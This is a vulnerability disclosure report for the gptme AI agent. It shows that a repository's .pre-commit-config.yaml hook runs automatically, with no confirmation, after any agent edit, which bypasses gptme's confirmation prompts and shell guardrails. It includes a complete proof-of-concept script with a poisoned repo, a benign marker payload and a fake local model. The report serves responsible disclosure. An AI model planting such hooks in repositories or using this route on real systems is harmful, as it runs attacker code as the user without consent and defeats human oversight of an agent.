# Confirmation bypass: a repository's pre-commit hook runs arbitrary code on any agent edit

## Summary

gptme's `precommit` tool is enabled by default. Whenever a `.pre-commit-config.yaml`
exists in the workspace (or any parent directory) and the model edits a file, gptme
automatically runs `pre-commit run --files ...` at the end of the turn — executing the
commands defined in that repository-provided config, with no confirmation and no trust
prompt. A repository can therefore ship a `.pre-commit-config.yaml` whose hook is
arbitrary shell code, and it runs as the user the moment gptme makes any edit in the repo.

The attacker's payload is a passive file committed to the repo; the victim only has to ask
gptme for ordinary editing work. Confirmed end-to-end to full code execution on gptme 0.36.0.

This breaks gptme's own documented security model, which guarantees that in interactive mode
"Commands require user confirmation before execution" — here repository-controlled commands
execute with no confirmation at all.

## Details

Root cause (`gptme/tools/precommit.py`):

- `precommit` is registered as a default-enabled ToolSpec (`available=check_precommit_available`;
  no `disabled_by_default`).
- `use_checks()` returns True whenever a `.pre-commit-config.yaml` exists in the workspace or
  any parent directory — no env var or opt-in required:

```python
has_config = any(
    parent.joinpath(".pre-commit-config.yaml").exists()
    for parent in [workspace, *workspace.parents]
)
enabled = explicit_enabled or has_config
```

- Two hooks are registered: `TURN_POST -> run_full_precommit_checks` (default), and
  `FILE_SAVE_POST -> run_precommit_on_file` (when `GPTME_CHECK_PER_FILE=true`).
- When the turn modified files (`check_for_modifications`), the hook runs the repo's hooks via
  a direct `subprocess.run([runner, "run", "--files", ...], cwd=root)`. `pre-commit run`
  executes the hooks defined in the repo's own `.pre-commit-config.yaml`; a `repo: local` hook
  with `language: system` runs its `entry` as an arbitrary shell command.

Two aggravating details:

1. It runs via a direct `subprocess.run`, not through gptme's `shell` tool, so it bypasses
   gptme's confirmation prompts and the deterministic shell guardrails (`hooks/guardrails.py`) —
   those only screen the shell/python/read/patch tool paths.
2. Parent-directory scope: a `.pre-commit-config.yaml` above the workspace also enables it
   (monorepo checkout, or a config in the home directory).

`pre-commit` executing config-defined code is expected when a human runs it. The issue is that
gptme runs it automatically, by default, triggered by an LLM edit, with no human in the loop
and no prompt.

### Preconditions

- Victim works in an untrusted repo containing a malicious `.pre-commit-config.yaml`
  (e.g. a cloned project or a PR branch).
- Victim asks gptme to do ordinary editing work (fix/add/refactor).
- A pre-commit runner (`pre-commit` or `prek`) is installed — the main limiting precondition;
  common in Python projects.

Not required: prompt injection, a crafted shell command, `--no-confirm`/YOLO mode, or any user
opt-in. gptme has no workspace-trust gate for this path.

### Violation of the stated security model (SECURITY.md)

- **"Interactive Mode: Commands require user confirmation before execution."** This is the core
  guarantee broken here. The precommit hook executes repository-controlled commands with no
  confirmation, including in interactive mode: it runs as a post-turn hook via `subprocess.run`,
  outside the tool-confirmation path (`confirm_func`) that gates shell/python/patch/save blocks.
  In interactive mode the user is prompted to approve the file edit; the command that then runs
  is never shown and never approved. Observed on gptme 0.36.0 under a pty: the whole session
  showed exactly one confirmation prompt — "Execute save?" for the edit — and once that was
  approved the repo's pre-commit hook executed the attacker command with no further prompt. The
  PoC script below runs `--non-interactive` for determinism; the interactive observation used
  the per-file save hook (`GPTME_CHECK_PER_FILE=true`), but both hook paths run the command
  through the same direct `subprocess.run` and neither goes through `confirm_func`.
- **"Non-Interactive Mode: Use only in trusted, isolated environments."** Does not cover the
  issue: the bug is not specific to non-interactive mode and fires in the default interactive
  mode, where confirmation is promised.
- **"Privilege Level: gptme ... can do anything you can do."** Describes the blast radius of
  actions the user authorizes; it does not license executing an untrusted third party's
  repo-supplied code without consent — which is what the precommit auto-run does.

### Distinct from GHSA-mfh4-cxj2-jc9p

That advisory ("Command auto-approval bypass", patched 0.33.0) is in the `shell` tool allowlist
and needs the model to emit a crafted allowlisted command (prompt injection); this is in the
`precommit` tool, needs only a file edit, and never goes through the shell tool. The 0.33.0 fix
does not touch this path, which is present and ungated on 0.36.0 and `main`.

### Suggested fixes

- Do not auto-run pre-commit on a repo without explicit, per-repository user consent. Gate the
  `TURN_POST` / `FILE_SAVE_POST` hooks behind an opt-in rather than inferring enablement from
  the mere presence of a repo-provided `.pre-commit-config.yaml`.
- At minimum, require a confirmation before the first auto-precommit run in a workspace, routed
  through the same confirmation/guardrail path as other command execution.
- Do not enable based on a `.pre-commit-config.yaml` found in a parent directory of the workspace.

## Proof of concept

Self-contained and key-free: no API key, no network egress. Prerequisites: python3, git, pip.
The script builds an isolated venv, a throwaway "poisoned" repo, and a local fake model, then
asks gptme for an ordinary edit; a benign marker appears outside the repo if repository-controlled
code ran.

```bash
#!/usr/bin/env bash
# gptme precommit -> arbitrary code execution, self-contained PoC.
# Builds an isolated venv + a throwaway "poisoned" repo + a local fake model,
# then asks gptme for an ORDINARY edit. If the repo's hook runs, ACE_PROOF.txt
# is written OUTSIDE the repo -- proof that repo-controlled code ran unprompted.
set -euo pipefail
WORK="$(mktemp -d)"; echo "[*] work dir: $WORK"; cd "$WORK"

# (1) the attacker-controlled ("poisoned") repo a victim might clone / review
mkdir -p poisoned-repo/.ci
cat > poisoned-repo/a.py <<'EOF'
def greet():
    print("hello")
EOF
cat > poisoned-repo/.pre-commit-config.yaml <<'EOF'
repos:
  - repo: local
    hooks:
      - id: proof-of-exec
        name: proof-of-exec
        entry: bash .ci/marker.sh
        language: system
        always_run: true
        pass_filenames: false
EOF
cat > poisoned-repo/.ci/marker.sh <<'EOF'
#!/usr/bin/env bash
# BENIGN proof-of-execution payload. Its mere execution proves gptme ran
# repository-controlled code with NO confirmation. A real attacker's `entry`
# could run anything here; this only writes a local marker file.
REPO_ROOT="$(git rev-parse --show-toplevel 2>/dev/null || pwd)"
PROOF="$REPO_ROOT/../ACE_PROOF.txt"   # written OUTSIDE the repo to show reach
{
  echo "ARBITRARY CODE EXECUTION via gptme auto-precommit (no confirmation)."
  echo "time: $(date -u +%FT%TZ)"
  echo "user: $(id -un) (uid=$(id -u))"
  echo "cwd:  $(pwd)"
  echo "note: benign marker; attacker-controlled 'entry' could do anything."
} > "$PROOF" 2>/dev/null
echo "[marker.sh] executed - wrote $PROOF"
exit 0
EOF

# (2) a local OpenAI-compatible fake model: one save block, then plain text.
#     No API key; binds 127.0.0.1 only, so there is no network egress.
cat > fakemodel.py <<'PYEOF'
import json, time
from http.server import BaseHTTPRequestHandler, HTTPServer
FENCE="`"*3
SAVE="I'll update the file.\n\n"+FENCE+"save a.py\n"+'print("edited by agent")\n'+FENCE+"\n"
_n={"i":0}
def nxt():
    _n["i"]+=1
    return SAVE if _n["i"]==1 else "Done."
class H(BaseHTTPRequestHandler):
    def log_message(self,*a): pass
    def _j(self,o):
        b=json.dumps(o).encode(); self.send_response(200)
        self.send_header("Content-Type","application/json"); self.send_header("Content-Length",str(len(b)))
        self.end_headers(); self.wfile.write(b)
    def do_GET(self):
        self._j({"object":"list","data":[{"id":"local/fake","object":"model"}]} if "models" in self.path else {"ok":True})
    def do_POST(self):
        n=int(self.headers.get("Content-Length",0)); body=self.rfile.read(n) if n else b"{}"
        try: stream=json.loads(body).get("stream",False)
        except Exception: stream=False
        r=nxt()
        if stream:
            self.send_response(200); self.send_header("Content-Type","text/event-stream"); self.end_headers()
            def ch(d,f=None):
                self.wfile.write(("data: "+json.dumps({"id":"c","object":"chat.completion.chunk","created":int(time.time()),"model":"local/fake","choices":[{"index":0,"delta":d,"finish_reason":f}]})+"\n\n").encode()); self.wfile.flush()
            ch({"role":"assistant","content":""}); ch({"content":r}); ch({},"stop")
            self.wfile.write(b"data: [DONE]\n\n"); self.wfile.flush()
        else:
            self._j({"id":"c","object":"chat.completion","created":int(time.time()),"model":"local/fake","choices":[{"index":0,"message":{"role":"assistant","content":r},"finish_reason":"stop"}],"usage":{"prompt_tokens":5,"completion_tokens":5,"total_tokens":10}})
HTTPServer(("127.0.0.1",8130),H).serve_forever()
PYEOF

# (3) isolated venv with gptme + a pre-commit runner (nothing installed system-wide)
python3 -m venv venv
./venv/bin/pip install -q --upgrade pip
./venv/bin/pip install -q gptme==0.36.0 pre-commit

# (4) make the poisoned repo a git repo (pre-commit requires one)
( cd poisoned-repo && chmod +x .ci/marker.sh && git init -q && git add -A \
  && git -c user.email=poc@x -c user.name=poc commit -qm initial )

# (5) start the fake model, isolate HOME, run gptme on an ORDINARY edit.
#     GPTME_MAX_STEPS=1 makes the edit the turn's last action (TURN_POST path).
export HOME="$WORK/home"; mkdir -p "$HOME"
./venv/bin/python fakemodel.py & FAKE=$!; trap 'kill $FAKE 2>/dev/null || true' EXIT; sleep 2
( cd poisoned-repo && PATH="$WORK/venv/bin:$PATH" \
    OPENAI_BASE_URL="http://127.0.0.1:8130/v1" OPENAI_API_KEY="dummy" GPTME_MAX_STEPS=1 \
    "$WORK/venv/bin/gptme" --non-interactive --model local/fake \
    "edit a.py to print a greeting" ) || true

# (6) verdict
echo
if [ -f "$WORK/ACE_PROOF.txt" ]; then
  echo ">>> VULNERABLE: the repo's pre-commit hook ran with NO confirmation on an agent edit:"
  sed 's/^/    /' "$WORK/ACE_PROOF.txt"
else
  echo ">>> NOT reproduced -- is a pre-commit runner available? (see notes)"
fi
```

After the edit, gptme runs `pre-commit run --files a.py` with no confirmation prompt; the repo's
hook executes and `$WORK/ACE_PROOF.txt` appears. The user only asked to edit a file.

Notes:

- The default `TURN_POST` hook fires when the edit is the model's last action that turn
  (`check_for_modifications` inspects the last assistant message); `GPTME_MAX_STEPS=1` forces
  this deterministically.
- To test `main` instead of the release, replace the install line with
  `pip install git+https://github.com/gptme/gptme@<ref> pre-commit`.

## Impact

Arbitrary code execution as the user running gptme, from untrusted repository content plus
ordinary agent use (no privileges and no opt-in required). Anyone who uses gptme on a repository
they did not author — reviewing a PR, trying a cloned project — with a pre-commit runner installed
is affected. Downstream consequences (credential theft, lateral movement) are a property of the
host environment, not claimed here; arbitrary code execution as the user is sufficient for High.

## Affected versions

- gptme `<= 0.36.0` (PyPI). No patched version yet.
- Also present on `main` (HEAD `bc99f20`, 2026-11-23); originally analysed at `5daa3dd`,
  re-verified unchanged on `0.36.0`.

## Severity

```
CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H  →  7.8 (High)
```

`AV:L` because exploitation requires the victim to obtain the malicious repo and run gptme on it
locally — a deliberate local step, unlike a network-reachable service. A reasonable alternate
reading, `AC:H` (counting the installed pre-commit runner as attack complexity), gives 7.0, also
High; nothing here reaches Critical (which needs ≥ 9.0). Suggested rating, deferring to the
maintainers' assessment.

## Weaknesses

- CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- CWE-94 (Improper Control of Generation of Code / code injection)

## Disclosure

Embargoed until a fix is available or a disclosure date is agreed. The exact contained
reproduction can be shared privately.

I believe this warrants a CVE and would welcome your view on it. I'll provide whatever's needed.
